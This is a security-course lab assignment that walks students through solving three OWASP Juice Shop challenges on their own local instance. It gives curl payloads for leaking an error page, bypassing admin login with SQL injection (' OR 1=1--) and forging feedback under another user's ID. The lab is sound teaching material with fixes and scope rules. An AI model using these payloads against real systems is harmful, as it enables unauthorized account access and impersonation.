# Q6 — Capture three OWASP Juice Shop flags

> **Rules of engagement:** attack **only your own** Juice Shop on `localhost`. Never test any
> other site or another student's machine. Run it only on a network you trust, and stop it when
> done. The three bugs below are classic, well-documented Juice Shop challenges.

## Setup
Run Juice Shop **v20.5.0** in CTF mode. CTF mode prints a signed **flag** when you solve a
challenge; the flag is `HMAC-SHA1(challenge_name, CTF_KEY)`, so it is unique to your key.

Docker (safest, binds to loopback):
```bash
docker run --rm -p 127.0.0.1:3000:3000 \
  -e NODE_ENV=ctf -e CTF_KEY="<your-ctf-key>" bkimminich/juice-shop
```
Release archive (no Docker): download the build matching your OS + Node major version from the
releases page, then:
```bash
NODE_ENV=ctf CTF_KEY="<your-ctf-key>" npm start   # PowerShell: $env:NODE_ENV="ctf"; ...
```
The archive binds to **every** interface — firewall port 3000 or wrap `.listen()` to bind
`127.0.0.1` only. Open http://localhost:3000, then find the hidden **Score Board**.

## The three challenges

### 1. Error Handling — *"an error that is neither very gracefully nor consistently handled"*
Send input the server can't parse so an unhandled exception leaks a stack/error page. Example:
```bash
curl "http://127.0.0.1:3000/rest/track-order/%27"   # a lone quote -> SyntaxError page
```
OWASP: **A05 Security Misconfiguration / improper error handling**. Fix: catch errors centrally,
return a generic message, never expose stack traces.

### 2. Login Admin — *log in as the administrator*
Classic **SQL injection** in the login query. The backend builds SQL by string concatenation,
so an email of `' OR 1=1--` returns the first user (admin) and you're authenticated:
```bash
curl http://127.0.0.1:3000/rest/user/login -H 'Content-Type: application/json' \
  --data '{"email":"'"'"' OR 1=1--","password":"x"}'
```
OWASP: **A03 Injection**. Fix: parameterised queries / an ORM, never string-built SQL.

### 3. Forged Feedback — *post feedback in another user's name*
The feedback form sends a `UserId`. The server trusts the client's `UserId` instead of taking
it from the session, so you can submit feedback attributed to someone else. Solve the captcha
(`GET /rest/captcha/` returns the puzzle **and** its answer) and POST with a different `UserId`:
```bash
curl http://127.0.0.1:3000/api/Feedbacks/ -H 'Content-Type: application/json' \
  --data '{"captchaId":0,"captcha":"<answer>","comment":"test","rating":1,"UserId":<other-id>}'
```
OWASP: **A01 Broken Access Control / IDOR**. Fix: derive the owner server-side from the session,
never trust a client-supplied id.

## Collect the flags
Use the lab's `flags.py` (socket.io client) — it connects to your running shop and prints every
solved challenge with its flag. Submit them as `Challenge name: flag`, one per line.

## Files
- `flags.py` — prints earned flags from a running shop.
